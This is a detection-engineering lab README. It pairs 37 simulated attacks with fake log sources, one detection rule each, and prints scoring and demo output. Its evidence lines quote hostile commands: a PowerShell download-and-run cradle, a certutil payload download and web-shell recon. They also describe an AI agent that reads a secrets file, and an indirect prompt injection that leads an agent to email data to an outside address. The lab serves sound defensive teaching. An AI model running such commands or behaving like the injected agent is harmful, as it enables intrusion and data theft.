# Lab: 37 attacks, 18 log sources, one detection rule each

> **Cheat sheet:** [32 cyberattacks and their detection signals](../../03-attacks-and-detection-signals.md). This lab turns the infographics' columns (threat, what to watch for, where to check) into running code: the 23 original attacks, plus 14 added in Dec 2026 for the AI-era threats and the thin spots of the attack-types taxonomy (account takeover, fileless malware, network scanning, SYN flood, device code phishing, quishing, infostealer token replay, wiper, AI-generated phishing, deepfake impersonation, malicious AI agent, data poisoning, model theft, adversarial input).
> **Builds on (linked, not rebuilt):** [SIEM lab and Sigma-style rules](../../../cybersecurity-track/06-siem-sentinel-splunk/README.md) · [KQL and SPL cheat sheet](../../../cybersecurity-track/06-siem-sentinel-splunk/05-kql-spl-cheat-sheet.md) · [EDR alert investigation](../../../cybersecurity-track/07-edr-xdr-mdr/04-investigating-an-edr-alert.md) · [Cloud logging and detection](../../../cybersecurity-track/10-cloud-security/03-cloud-logging-and-detection.md) · [DNS log analyzer](../../../cybersecurity-track/02-networking/04-dns-dhcp-http-tls.md#41-the-lab-dns-log-analyzer) · [Database activity monitoring](../../../cybersecurity-track/11-database-security/03-activity-monitoring-and-siem.md) · [AI SOC and SOAR playbooks](../../../brightix-course/m06-ai-security-monitoring-and-soc/labs/ai-soar-playbooks/README.md) (what happens **after** an alert: enrichment, correlation, response)

**Time:** 90-120 minutes. **Tests:** 98, all offline. Standard library + `aisec_lab` only, deterministic. **Only test systems you own or have written permission to test.**

All data is **fake**: public IPs come from the documentation ranges 192.0.2.0/24, 198.51.100.0/24 and 203.0.113.0/24, ASNs from the documentation ASN ranges, domains end in `example.com` / `.net` / `.org` / `.example`, users are first names `@example.com`, CVE IDs are `CVE-2099-xxxx`, phone numbers are 555-01xx, and the AWS account is the documentation ID `111122223333`. The "payload" in the fileless scenario is base64 of `Write-Output 'FAKE lab payload: nothing runs'`, the malware family is a made-up name, and nothing in the lab sends packets or runs a command. A test enforces the fake-data rules.

![The original 23 attacks: signal and log source (the 14 Dec 2026 additions are in the tables below)](../../../images/cs-attacks-detection-signals.svg)

## Goal

1. Generate one day of logs for **18 log sources** (`make_fixtures.py` → `fixtures/*.jsonl`): benign noise, **tricky benign look-alikes**, and **37 planted attacks**, one per rule. `fixtures/ground_truth.json` records which events are planted, and only the scorer reads it, never the rules.
2. Run **one rule per attack** (`detectors.py`). Each rule implements the infographic's "what to watch for" signal and emits alerts with an **ATT&CK tag, severity, evidence and the sources it used**.
3. Score it: **detected?**, true positives, cross-scenario hits, **false positives on benign noise**, precision.
4. Answer the manager's question: **which log source would have caught it**, which sources to onboard first, and what you miss **with only IdP + EDR**.

## Concept

**DBA analogy.** Each log source is a table. A detection rule is a saved query with a `WHERE` (the signal), a `GROUP BY` (the entity: user, source IP, host, token), a `HAVING` (the threshold) and sometimes a join to a baseline table (last week's behaviour, like comparing today's AWR with a baseline snapshot). If the table was never loaded (the source was never onboarded), the query has nothing to run on. The "drop one source" table in the demo is a dependency report: which reports break if you drop this table?

**SOC analogy.** Precision is "how many of my alerts were real". Recall is "how many real attacks did I alert on". The lab measures both against ground truth, the way you test a rule with a true-positive sample and a benign sample before you ship it ([detection engineering: testing detections](../../../cybersecurity-track/06-siem-sentinel-splunk/02-detection-engineering.md#24-testing-detections)).

### The 18 log sources

| Key | File | Stands for | Rules that need it |
|---|---|---|---|
| `idp` | `idp_signins.jsonl` | Entra ID `SigninLogs` + `AuditLogs`, Okta System Log (Okta keeps both in one stream, like this file). Inbox-rule events stand in for the M365 unified audit log | spray, stuffing, push bombing, session hijack, consent, spearphish, vishing, account takeover, device code, quishing (+ infostealer context) |
| `edr` | `edr_process.jsonl` | Defender for Endpoint / CrowdStrike / Sysmon: process, file, registry, logon, **memory** (injection, reflective load) and **network** events | ClickFix, web shell, LOLBin, ransomware, lateral movement, fileless, infostealer, wiper, malicious AI agent |
| `dns` | `dns.jsonl` | Resolver query logs, Zeek `dns.log` | DNS tunnelling |
| `netflow` | `netflow.jsonl` | Zeek `conn.log` (with `conn_state`: SF complete, S0 half-open, REJ rejected), VPC Flow Logs, NDR | C2 beaconing, network scanning, SYN flood |
| `waf` | `waf.jsonl` | WAF / CDN access logs | SQL injection, DDoS |
| `api` | `api_gateway.jsonl` | API gateway access logs | API token abuse |
| `cloud` | `cloud_audit.jsonl` | CloudTrail, Azure Activity | cloud misconfiguration |
| `edge` | `edge_appliance.jsonl` | VPN / firewall syslog | edge exploitation |
| `ci` | `ci.jsonl` | CI dependency-verification steps | supply chain |
| `agent` | `agent_tools.jsonl` | Agent / MCP gateway traces | indirect prompt injection |
| `helpdesk` | `helpdesk_calls.jsonl` | ITSM call and ticket records | vishing (optional: adds context) |
| `dlp` | `dlp.jsonl` | DLP / CASB | data exfiltration, insider (optional: raises severity) |
| `email` | `email_clicks.jsonl` | Click events (`UrlClickEvents`, Proofpoint TAP) **and** message verdicts (`EmailEvents`: QR detected, intent, sender-domain age from threat intel) | spearphishing, quishing, AI-generated phishing |
| `db` | `db_audit.jsonl` | Oracle Unified Audit + DAM row counts | insider threat |
| `payments` **new** | `payments.jsonl` | Finance / ERP payment and vendor-master audit (SAP, Oracle EBS AP, treasury platforms) | deepfake impersonation |
| `calls` **new** | `call_records.jsonl` | Call and meeting records (Teams call records, Zoom, PBX CDRs): caller, claimed identity, external tenant | deepfake impersonation (optional: raises severity) |
| `mlops` **new** | `mlops_audit.jsonl` | ML pipeline, dataset and model-registry audit (MLflow, SageMaker, Vertex AI, Azure ML, DVC): ingests with manifest vs computed hash, training jobs, artifact downloads | data poisoning, model theft |
| `inference` **new** | `inference_api.jsonl` | Model inference API / AI gateway logs (Bedrock, Azure OpenAI, Vertex endpoints, an LLM gateway): key, client IP, input, scores requested, prediction, confidence | adversarial input, model theft (optional: extraction branch) |

`email_clicks` and `db_audit` are two sources beyond the first infographic's list: "link clicks" and "DBA data access" need their own tables. The four **new** sources are what the AI-era rows need: the newer infographic says "AI logs", "cloud logs" and "SOC", and in practice that means the ML pipeline and registry audit, the inference/AI gateway log, and the finance and call records that show a deepfake's result. Most SOCs do not collect any of them yet, which is the real finding of section 7. Some sources hold **history days** (IdP 7 days, EDR logons 7, DLP, DB audit and MLOps 14, inference 2), because baselines need history.

### The rules (signal → logic)

| Attack | Rule logic (thresholds in `CONFIG`) |
|---|---|
| Password spraying | per source IP, 30-min window: ≥10 distinct users, ≤3 failures each, <30% "unknown user" |
| Credential stuffing | per ASN + user agent, 10 min: ≥30 password attempts, ≥30% unknown users; critical if any succeeded |
| MFA push bombing | per user: an approval preceded by ≥5 denied/timed-out pushes in 30 min |
| Session hijacking | same `session_id` later used with `auth=token` from a new IP **and** new ASN |
| OAuth consent abuse | consent to an unverified app with any high-risk scope; critical with `offline_access` |
| ClickFix | `explorer.exe` → PowerShell/mshta/cmd with a download cradle or `-enc`, **and** a matching `RunMRU` write within 2 min |
| Web shell | parent in {w3wp, httpd, nginx, java, php-cgi…}, child in {cmd, powershell, sh, whoami, net…} |
| LOLBin abuse | per-binary argument patterns (`certutil -urlcache`, `regsvr32 /i:http … scrobj.dll`, `mshta http`, `rundll32 javascript:`) |
| Ransomware | per host + process, 60 s: ≥30 renames that change the extension, ≥80% to one new extension (+ shadow-copy deletion in the evidence) |
| Lateral movement | admin logons today to (account, source, destination) pairs never seen in 7 days of history; ≥2 new destinations in 60 min |
| DNS tunnelling | per **base domain**: ≥50 unique subdomains, average longest label ≥25 characters, average Shannon entropy ≥3.5 bits/char; allow-list for known hash-lookup services |
| C2 beaconing | per (src, dst, port): ≥20 connections, mean gap 10 s to 1 h, **coefficient of variation ≤ 0.1**; allow-list for known agents |
| SQL injection | ≥3 requests from one source matching SQL **syntax** patterns (after URL-decoding) |
| API token abuse | a token seen from a new IP whose first 10 minutes reach ≥ max(5 × the token's median per 10 min, 50) calls |
| Data exfiltration | today's bytes to non-corporate destinations ≥ max(20 × the user's daily median, 200 MB) |
| Cloud misconfiguration | public-access-block removed, `Principal: "*"` without a condition, `0.0.0.0/0` on admin/DB ports (22, 3389, 1521…), public blob access |
| Edge exploitation | critical IPS signature on a device, then within 60 min an account creation or config change by an unknown actor or from outside the management subnet |
| DDoS | ≥3 consecutive minutes at ≥ max(10 × median req/min, 50) **and** ≥20% 5xx |
| Spearphishing | email click → interactive sign-in for that user from an ASN not in their history, within 30 min |
| Vishing | help-desk MFA-reset call → IdP MFA reset within 60 min → new-ASN device/sign-in within 2 h; critical if callback not verified; **medium "degraded" alert if help-desk data is missing** |
| Supply chain | `dependency_verify` with digest ≠ lockfile, signature ≠ valid, or an unknown builder |
| Indirect prompt injection | in one trace: an external `read`, then a `tool_call` not in `approved_plan`; critical for sink tools (send_email, http_post…) |
| Insider threat | DBA query/export ≥100k rows at an hour outside that DBA's 14-day baseline hours; critical if a DLP copy follows within 2 h |
| **Added Dec 2026** | |
| Account takeover | today's sign-in from an ASN **and** a device never seen for the user, then within 60 min an MFA-method registration, inbox rule or profile change; critical with ≥2 kinds of change |
| Fileless malware | script host with `-enc` / `FromBase64String` / `Reflection.Assembly::Load` **and** a memory event (injection, reflective load) from it within 5 min **and** no file written by it; critical if the parent is Office/WMI |
| Network scanning | per source, 5 min: ≥100 distinct host:port pairs **and** ≥50% rejected/unanswered (`REJ`, `S0`); allow-list for the authorised scanner |
| SYN flood | per destination:port per minute: ≥ max(10 × median, 100) attempts **and** ≥50% half-open (`S0`) for ≥2 consecutive minutes |
| Device code phishing | device-code-flow sign-in for a user with **no** device-code sign-in in the 7-day history; critical from a new ASN |
| Quishing | message with `qr_detected`, then within 2 h a **mobile** sign-in from a new ASN on an unknown device |
| Infostealer token replay | non-browser process reads browser `Login Data` / `Cookies` (or an EDR "stealer" detection); critical if that user's **token** is then used from a new ASN within 24 h (IdP optional) |
| Wiper | one process deletes/overwrites ≥50 files in 60 s **and** a raw-disk write (MBR) or shadow-copy deletion on that host within 30 min |
| AI-generated phishing | sender domain within edit distance 2 of a trusted vendor, ≤30 days old, intent in {payment change, urgent wire, gift cards}. The `ai_text_score` field is **deliberately ignored** |
| Deepfake impersonation | payment or bank change requested by an **executive identity** via call/video, urgent or new beneficiary, **no callback**; critical with a matching external call record (calls optional) |
| Malicious AI agent | agent runtime spawns a shell command that is not on its allow-list (or chains with `;`, `&`, `|`), or its host talks to a domain outside the agent egress allow-list; critical with both |
| Data poisoning | dataset ingest from a source outside the approved prefix **or** computed hash ≠ manifest; critical if a training job uses that version without review |
| Model theft | model-weight bytes per identity today ≥ max(10 × its daily median, 2 GB), critical from a new IP; with inference logs also: ≥ max(20 × hourly median, 300) calls in 60 min, ≥90% unique inputs, ≥90% asking for full scores |
| Adversarial input | per key + model, 10 min: ≥20 requests, ≥80% near-duplicates of the first (difflib ratio ≥0.85), mean confidence ≤0.65 and label flips |

Two pieces of signal maths are worth knowing by heart:

- **Shannon entropy** of a string = −Σ p(c) · log2 p(c) over its characters. `aaaa` = 0, `abab` = 1, `abcd` = 2, 16 equally used hex digits = 4 bits/char. The planted base32 labels score about 4.46. Short readable names score much lower.
- **Coefficient of variation** of the gaps between connections = standard deviation ÷ mean. Gaps of 60, 60, 60 → 0. Gaps of 50 and 70 → 10/60 = 0.167. The planted beacon (60 s ± 3 s) → 0.03. The chat keep-alive (10 to 50 s) → about 0.4.

## Steps

1. **Run the demo** (below) and read section 2. Every planted attack (37/37) is found, and there is still **one** false positive.
2. **Read the false positive.** `it.ops2` is a new admin on day one, logging on to two servers for the first time. It is the classic lateral-movement false positive. Fix it in the data model, not by muting the rule: join HR joiner data or change tickets. Or try `run_all(ds, config={"lateral_min_new_dsts": 3})`: the false positive disappears and the attack (3 hosts) is still caught. A tighter threshold always buys precision with recall. Here it was cheap, but next time the attacker may touch only two hosts.
3. **Read the two cross-scenario hits.** The DLP exfiltration rule also fired on the **insider's** USB copy, and the session-hijacking rule also fired on the **infostealer's** token replay (`dara`). That is not noise: two independent rules caught one incident, one from the endpoint (the cause) and one from the IdP (the effect). Correlate them into one case (see the [SOAR lab](../../../brightix-course/m06-ai-security-monitoring-and-soc/labs/ai-soar-playbooks/README.md)).
4. **Look at what the allow-lists hide** (section 4). The antivirus hash lookups look exactly like DNS tunnelling, and the monitoring agent beacons more regularly than the malware (CV 0). An allow-list is a decision: keep it short, reviewed and visible.
5. **Break the AND in ClickFix.** Delete the registry events from the EDR data: `D.r_clickfix(dict(ds, edr=[e for e in ds["edr"] if e["event_type"] != "registry"]), D.CONFIG)` returns nothing. With the process signal alone you would also alert on every admin who pastes a one-liner, so decide which you want.
6. **Evade the beacon rule.** In `make_fixtures.gen_netflow`, change the jitter from `uniform(-3, 3)` to `uniform(-25, 25)` (about 40%), re-run `make_fixtures.py`, then run the demo. C2 beaconing is now **missed**, which is why the cheat sheet tells you to also look at byte regularity, rare destinations and TLS fingerprints. (Then put it back, or the fixture test fails as a reminder.)
7. **Read sections 6 and 7.** Without the IdP you lose 10 detections, without EDR 9, and with IdP + EDR alone you keep 17 of 37. Four of the six AI-era rules (deepfake, poisoning, model theft, adversarial input) need a source most SOCs do not collect yet (payments, MLOps, inference). Write a one-paragraph log-onboarding proposal from these numbers.
8. **Prove the AI-phishing rule ignores "AI-written".** The planted lure scores 0.31 on `ai_text_score`, and the harmless vendor newsletter scores 0.97. Flip every score (`1 - score`) and re-run `D.r_aiphish`: the result does not change. Then change the look-alike domain's age to 900 days: the alert disappears, which is why the cheat sheet also says "verify bank changes by callback" (a process control, not a detection).
9. **Wiper vs ransomware.** The wiper drops `README_RECOVER_FILES.txt`, but nothing is renamed, so the ransomware rule stays quiet and the wiper rule fires on deletes **plus** the MBR write. Remove the `raw_disk_access` events: the wiper alert disappears too, because 120 deletes alone look like the 200-file temp cleanup on `WS-012`.
10. **Model theft without the inference log.** `run_all(ds, set(FX.SOURCES) - {"inference"})`: the registry branch still catches the 36 GB weight download, but the 600-call extraction run is invisible. Stealing a model through its API leaves no file download at all.

## Run

```text
.venv/Scripts/python cheat-sheets/labs/detection-signals/make_fixtures.py     # optional: regenerate fixtures
.venv/Scripts/python cheat-sheets/labs/detection-signals/demo.py
.venv/Scripts/python -m pytest cheat-sheets/labs/detection-signals -q -p no:cacheprovider
```

## Real demo output

```text
== 1. Eighteen fake log sources (one day, 2026-11-03 UTC; some with history days) ==
  source       file                   events  planted  real-world example
  IdP          idp_signins.jsonl         913       84  Entra ID SigninLogs/AuditLogs, Okta System Log
  EDR          edr_process.jsonl         870      267  Defender for Endpoint, CrowdStrike, Sysmon + 4624
  DNS          dns.jsonl                 830      150  Windows DNS analytic log, Infoblox, Route 53 Resolver, Zeek dns.log
  NDR/flow     netflow.jsonl            3878     1480  Zeek conn.log, VPC Flow Logs, NDR
  WAF          waf.jsonl                1038      567  AWS WAF, Azure Front Door, Cloudflare, F5
  API gw       api_gateway.jsonl        1471      400  Apigee, Kong, AWS API Gateway, APIM
  Cloud audit  cloud_audit.jsonl         157        3  CloudTrail, Azure Activity Log, GCP Audit Logs
  Edge appl.   edge_appliance.jsonl      151        4  IPS, admin, config, account events
  CI           ci.jsonl                  112        1  dependency and provenance verification steps
  Agent logs   agent_tools.jsonl          94        3  agent gateway / MCP gateway logs
  Help desk    helpdesk_calls.jsonl       12        1  ITSM
  DLP          dlp.jsonl                 206        7  Purview, Netskope, endpoint DLP
  Email        email_clicks.jsonl         77        3  Defender for Office 365 UrlClickEvents/EmailEvents, Proofpoint TAP
  DB audit     db_audit.jsonl            318        2  Oracle Unified Audit + a DAM tool for row counts
  Payments     payments.jsonl             28        1  SAP, Oracle EBS AP, treasury platforms
  Calls        call_records.jsonl         17        1  Teams/Zoom call records, PBX CDRs
  MLOps        mlops_audit.jsonl          80        6  MLflow, SageMaker, Vertex AI, Azure ML, DVC
  Inference    inference_api.jsonl      1406      640  Bedrock, Azure OpenAI, Vertex endpoints, LLM gateways
  total: 11658 events, 37 planted attack scenarios

== 2. Scorecard: one rule per attack, all sources onboarded ==
  group             attack                     needs               found alerts  TP  X  FP  prec  severity ATT&CK (verify)
  Identity & access Password spraying          IdP                 yes        1   1  0   0  100%  high     T1110.003
  Identity & access Credential stuffing        IdP                 yes        1   1  0   0  100%  critical T1110.004
  Identity & access MFA push bombing           IdP                 yes        1   1  0   0  100%  high     T1621
  Identity & access Session hijacking          IdP                 yes        2   1  1   0  100%  high     T1539, T1550.004, T1557
  Identity & access OAuth consent abuse        IdP                 yes        1   1  0   0  100%  critical T1528, T1550.001
  Endpoint & server ClickFix                   EDR                 yes        1   1  0   0  100%  high     T1204.004, T1059.001
  Endpoint & server Web shell                  EDR                 yes        2   2  0   0  100%  high     T1505.003
  Endpoint & server LOLBin abuse               EDR                 yes        2   2  0   0  100%  high     T1218, T1105
  Endpoint & server Ransomware                 EDR                 yes        1   1  0   0  100%  critical T1486, T1490
  Network           Lateral movement           EDR                 yes        2   1  0   1   50%  high     T1021, T1078
  Network           DNS tunnelling             DNS                 yes        1   1  0   0  100%  high     T1071.004, T1048, T1572
  Network           C2 beaconing               NDR/flow            yes        1   1  0   0  100%  high     T1071.001, T1573
  Cloud, web & API  SQL injection              WAF                 yes        1   1  0   0  100%  high     T1190
  Cloud, web & API  API token abuse            API gw              yes        1   1  0   0  100%  critical T1550.001, T1528
  Cloud, web & API  Data exfiltration          DLP                 yes        2   1  1   0  100%  high     T1567.002, T1052.001
  Cloud, web & API  Cloud misconfiguration     Cloud audit         yes        3   3  0   0  100%  high     T1530, T1686.001
  Cloud, web & API  Edge exploitation          Edge appl.          yes        1   1  0   0  100%  critical T1190, T1136, T1098
  Cloud, web & API  DDoS                       WAF                 yes        1   1  0   0  100%  high     T1498, T1499.002
  Other high-impact Spearphishing              Email + IdP         yes        1   1  0   0  100%  high     T1566.002, T1557, T1078.004
  Other high-impact Vishing                    Help desk + IdP     yes        1   1  0   0  100%  critical T1566.004, T1684.001, T1098.005
  Other high-impact Supply-chain attack        CI                  yes        1   1  0   0  100%  critical T1195.002, T1195.001
  Other high-impact Indirect prompt injection  Agent logs          yes        1   1  0   0  100%  critical ATLAS AML.T0051.001
  Other high-impact Insider threat             DB audit + DLP      yes        1   1  0   0  100%  critical T1213, T1005, T1052.001
  Identity & access Account takeover           IdP                 yes        1   1  0   0  100%  critical T1078.004, T1098.005, T1114.003, T1564.008
  Endpoint & server Fileless malware           EDR                 yes        1   1  0   0  100%  critical T1059.001, T1027, T1055, T1620
  Network           Network scanning           NDR/flow            yes        1   1  0   0  100%  high     T1046, T1595.001
  Taxonomy extras   SYN flood                  NDR/flow            yes        1   1  0   0  100%  high     T1498.001, T1499.001
  Taxonomy extras   Device code phishing       IdP                 yes        1   1  0   0  100%  critical T1566.002, T1528
  Taxonomy extras   Quishing (QR phishing)     Email + IdP         yes        1   1  0   0  100%  high     T1566.001, T1557
  Taxonomy extras   Infostealer token replay   EDR + IdP           yes        1   1  0   0  100%  critical T1555.003, T1539, T1550.004
  Taxonomy extras   Wiper                      EDR                 yes        1   1  0   0  100%  critical T1485, T1561.002, T1490
  AI threats        AI-generated phishing      Email               yes        1   1  0   0  100%  high     T1566.002, T1583.001, ATLAS AML.T0052
  AI threats        Deepfake impersonation     Calls + Payments    yes        1   1  0   0  100%  critical T1684.001, T1566.004, ATLAS AML.T0088, AML.T0052.001
  AI threats        Malicious AI agent         EDR                 yes        1   1  0   0  100%  critical T1059, T1567, ATLAS AML.T0053, AML.T0086
  AI threats        Data poisoning             MLOps               yes        1   1  0   0  100%  critical ATLAS AML.T0020
  AI threats        Model theft                Inference + MLOps   yes        2   2  0   0  100%  critical ATLAS AML.T0025, AML.T0005.001
  AI threats        Adversarial AI input       Inference           yes        1   1  0   0  100%  high     ATLAS AML.T0043, AML.T0015
  detected 37/37 planted attacks | 45 alerts | 42 TP, 2 cross-scenario (X), 1 false positive(s)

== 3. One line of evidence per attack (what the analyst sees first) ==
  [high    ] Password spraying          203.0.113.50 failed against 14 accounts in 26 min, at most 1 attempt(s) per account
  [critical] Credential stuffing        48 password attempts, 73% unknown users, 3 IPs, successes: ['wen@example.com', 'zane@example.com']
  [high    ] MFA push bombing           7 denied/timed-out pushes, then approved at 16:15 UTC from 203.0.113.81
  [high    ] Session hijacking          session sid-0545 began at 192.0.2.10 (AS64500) and was replayed from 203.0.113.120 (AS64511, XE) with no re-auth
  [critical] OAuth consent abuse        consented to unverified app 'PDF Converter Pro' with Files.ReadWrite.All, Mail.Read + offline_access
  [high    ] ClickFix                   kofi pasted a command into Win+R: powershell -w hidden -nop -c "iex (iwr -useb https://verify-human.exam...
  [high    ] Web shell                  w3wp.exe spawned 2 shell(s): cmd.exe /c whoami; cmd.exe /c net user
  [high    ] LOLBin abuse               certutil.exe: certutil.exe -urlcache -split -f http://203.0.113.33/a.png C:\Users\Public\a.exe
  [critical] Ransomware                 C:\ProgramData\syshelper.exe renamed 120 files to '.lockd' after deleting shadow copies
  [high    ] Lateral movement           svc_backup logged on from WS-007 to 3 hosts it never used before: DC01, SRV-FS01, SRV-SQL01
  [high    ] DNS tunnelling             150 unique subdomains, avg longest label 48 chars, entropy 4.46 bits/char, top client 10.20.1.23 (150 queries, 1 client(s))
  [high    ] C2 beaconing               180 connections, every 60s, CV 0.030, avg 320 B out
  [high    ] SQL injection              7 requests with SQL payloads, 3 returned 5xx (the app may be passing input to the DB)
  [critical] API token abuse            tok_partner_billing used from new IP 203.0.113.150 (AS64510): 400 calls in 10 min vs baseline 5
  [high    ] Data exfiltration          3240 MB to ['drive.personal-storage.example'] vs daily median 37 MB
  [high    ] Cloud misconfiguration     deploy-temp: S3 Block Public Access removed
  [critical] Edge exploitation          'CVE-2099-0417 auth bypass attempt (fake CVE)' from 203.0.113.99 then admin_account_created, config_change, admin_login withi
  [high    ] DDoS                       8 minutes at up to 73 req/min (baseline 2), 49% 5xx, 131 sources
  [high    ] Spearphishing              clicked https://sso-portal.example.net/session/verify (sender payroll-notice.example.org), then signed in from 203.0.113.140 
  [critical] Vishing                    call call-201 from +1-555-0142 (callback verified: False) -> MFA reset by hd.agent3@example.com -> sign-in from AS64511
  [critical] Supply-chain attack        fastjsonx==3.2.0: digest != lockfile; signature invalid; untrusted builder
  [critical] Indirect prompt injection  read external content (vendor-invoices.example.org), then called off-plan tool 'send_email' -> drop@exfil-mail.example
  [critical] Insider threat             1,450,000 rows from ['HR.EMPLOYEES', 'SCHEMA:CUSTOMER'] at 02:13 UTC (baseline hours 8-18); then copy to USB: SanDisk (remova
  [critical] Account takeover           sign-in from 203.0.113.170 (AS65543, new) on unknown device dev-unknown-5120, then inbox_rule_created, mfa_method_registered,
  [critical] Fileless malware           winword.exe -> powershell.exe with an encoded command, then reflective_load, remote_thread_injection (into explorer.exe, powe
  [high    ] Network scanning           10.20.1.27 touched 300 host:port pairs (30 hosts, 10 ports) in 3 min, 89% rejected/unanswered
  [high    ] SYN flood                  4 minutes at up to 252 connection attempts/min (baseline 1), 90% half-open, 258 sources
  [critical] Device code phishing       device-code sign-in to Microsoft Office from 203.0.113.175 (AS65545, new); no device-code use in the history
  [high    ] Quishing (QR phishing)     QR code in mail from it-security-notice.example.net (3 days old), then mobile sign-in to OfficeHome from 203.0.113.178 (AS655
  [critical] Infostealer token replay   pdf_editor_crack.exe read browser stores ['Cookies', 'Login Data']; dara@example.com's token replayed from 203.0.113.185 (AS6
  [critical] Wiper                      hrsync.exe deleted/overwrote 120 files, wrote to \\.\PhysicalDrive0 (boot record), dropped 'README_RECOVER_FILES.txt' (looks 
  [high    ] AI-generated phishing      northwind-suppl1es.example imitates northwind-supplies.example (edit distance 1, 6 days old), intent 'payment_change'; AI-tex
  [critical] Deepfake impersonation     480,000 USD to acct-ending-0042 (new) requested by 'cfo@example.com' via video_call, no callback; call cr-601 came from exter
  [critical] Malicious AI agent         agent runtime spawned 2 off-list shell command(s) (powershell.exe -c Get-Content C:\agent\config\secrets.e...); egress to unk
  [critical] Data poisoning             unapproved source; hash != manifest (https://shared-drop.example.net/labels_v7.csv); label rate 0.21 vs usual 0.039; used by 
  [critical] Model theft                36 GB of risk-model-v5 weights in 4 downloads vs a daily median of 76 MB, from new IP 203.0.113.210
  [high    ] Adversarial AI input       40 near-duplicate inputs in 8 min (100% similar), mean confidence 0.50, 26 label flips; 14 variants scored 'ham'

== 4. Noise: false positives, cross-scenario hits, allow-listed look-alikes ==
  CROSS-SCENARIO  session_hijacking  session sid-0560 began at 192.0.2.10 (AS64500) and was replayed from 203.0.113.185 (AS65546, XJ) wit
  FALSE POSITIVE  lateral_movement   it.ops2 logged on from WS-019 to 2 hosts it never used before: SRV-APP02, SRV-WEB01
  CROSS-SCENARIO  data_exfiltration  2114 MB to ['USB: SanDisk (removable)', 'partner.example.org'] vs daily median 39 MB
  ALLOW-LISTED    dns_tunnelling     avlookup.example would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.11 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.12 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    c2_beaconing       10.20.1.13 -> 198.51.100.10:443 would alert without the allow-list
  ALLOW-LISTED    network_scanning   10.20.0.50 would alert without the allow-list
  tricky benign that did NOT alert: office-NAT password-expiry burst (6 users), one slow MFA approve,
    Wi-Fi->mobile IP change (same ASN), traveller with fresh MFA, verified-app consent, certutil -hashfile,
    w3wp->csc.exe, backup agent writing 150 files, chat keep-alive (CV ~0.4), flash sale (no 5xx),
    O'Brien / 'select a plan' / 'union station' searches, partner API IP change at normal rate,
    month-end report surge from a known IP, 1.5 GB video to SharePoint, verified MFA reset,
    org-only bucket policy, 0.0.0.0/0 on 443, routine VPN config change, nightly expdp job, daytime 150k-row query,
    room device's daily device-code sign-in, traveller's inbox rule on his known laptop, office MFA registration,
    QR parking pass + phone sign-in from home, SCCM encoded PowerShell, screen-reader hooks, browser reading its
    own cookies, 200-file temp cleanup, disk imager raw READ, marketing burst (handshakes complete), AI-written
    newsletter (AI score 0.97), real vendor's bank change, verified CEO payment, coding agent's git/pytest,
    reviewed training data, daily model deploy download, load test (identical, confident)

== 5. Which log source would have caught it ==
  attack                     this lab needs        optional    also visible in (real life)
  Password spraying          IdP                   -           VPN/edge auth logs, on-prem AD 4625/4771, Okta ThreatInsight
  Credential stuffing        IdP                   -           WAF/CDN bot management on /login, API gateway auth endpoints
  MFA push bombing           IdP                   -           Authenticator app logs, help-desk calls about 'random prompts'
  Session hijacking          IdP                   -           CASB / M365 audit (MailItemsAccessed), app logs with session IDs
  OAuth consent abuse        IdP                   -           Defender for Cloud Apps / app governance, M365 unified audit log
  ClickFix                   EDR                   -           Proxy/DNS (the cradle URL), email/web gateway (the lure page)
  Web shell                  EDR                   -           WAF (POSTs to new .aspx/.jsp files), file-integrity monitoring on web roots
  LOLBin abuse               EDR                   -           Proxy/DNS (the download), AppLocker/WDAC logs
  Ransomware                 EDR                   -           File-server audit (4663), backup alerts, canary files, SMB volume in NDR
  Lateral movement           EDR                   -           Windows Security 4624 type 3/10 in the SIEM, NDR (SMB/RDP/WinRM east-west)
  DNS tunnelling             DNS                   -           EDR DNS events (Sysmon 22), Zeek dns.log in NDR, firewall DNS inspection
  C2 beaconing               NDR/flow              -           Proxy logs, EDR network events (Sysmon 3), DNS (periodic lookups)
  SQL injection              WAF                   -           App/DB error logs (ORA-00933/ORA-01756 spikes), DAM, RASP
  API token abuse            API gw                -           Secrets-scanning alerts (the leak), WAF, cloud audit for the token's identity
  Data exfiltration          DLP                   -           CASB/proxy upload volume, NDR egress bytes, cloud storage audit
  Cloud misconfiguration     Cloud audit           -           CSPM findings (posture, not the change event), IaC scan in CI
  Edge exploitation          Edge appl.            -           NDR (odd traffic from the appliance), vendor integrity-check tool, EDR if supported
  DDoS                       WAF                   -           CDN/load-balancer metrics, NetFlow volume, upstream provider alerts
  Spearphishing              Email + IdP           -           Proxy/DNS (the lure domain), mailbox audit (new inbox rules)
  Vishing                    IdP                   Help desk   Telephony/IVR logs, ITSM ticket notes
  Supply-chain attack        CI                    -           Registry audit logs, SBOM diff, EDR on build runners
  Indirect prompt injection  Agent logs            -           MCP/agent gateway egress logs, DLP on the sink (mail, HTTP)
  Insider threat             DB audit              DLP         UEBA over DB audit + DLP + HR signals, PAM session recordings
  Account takeover           IdP                   -           M365 unified audit (New-InboxRule, Set-Mailbox), IdP risk detections, CASB
  Fileless malware           EDR                   -           PowerShell 4104 script-block logs, AMSI events, Sysmon 8/10 (remote thread, process access)
  Network scanning           NDR/flow              -           Firewall deny logs, IDS scan signatures, EDR network events
  SYN flood                  NDR/flow              -           Load-balancer SYN/backlog metrics, upstream DDoS provider alerts
  Device code phishing       IdP                   -           Entra SigninLogs AuthenticationProtocol=deviceCode, Teams/chat lure messages
  Quishing (QR phishing)     Email + IdP           -           Mobile threat defence / MDM logs, proxy logs on the phone (if managed)
  Infostealer token replay   EDR                   IdP         Proxy (the upload), IdP token-replay detections, dark-web log alerts
  Wiper                      EDR                   -           Backup alerts, file-server audit (4663), boot failures in monitoring
  AI-generated phishing      Email                 -           Mailbox audit (replies, forwarding), ERP vendor-master changes, domain-registration threat intel
  Deepfake impersonation     Payments              Calls       Finance mailboxes, bank fraud alerts, meeting-platform external-access logs
  Malicious AI agent         EDR                   -           Agent / MCP gateway tool-call logs, egress proxy, DNS
  Data poisoning             MLOps                 -           Object-storage audit (who wrote the file), CI for pipeline-config changes
  Model theft                MLOps                 Inference   Cloud storage data events, egress bytes, DLP on model files
  Adversarial AI input       Inference             -           AI gateway / WAF in front of the model, model-monitoring alerts

== 6. Onboarding priority: drop ONE source, count the detections you lose ==
  without IdP           lose 10: Password spraying, Credential stuffing, MFA push bombing, Session hijacking, OAuth consent abuse, Spearphishing, Vishing, Account takeover, Device code phishing, Quishing (QR phishing); weaker: Infostealer token replay
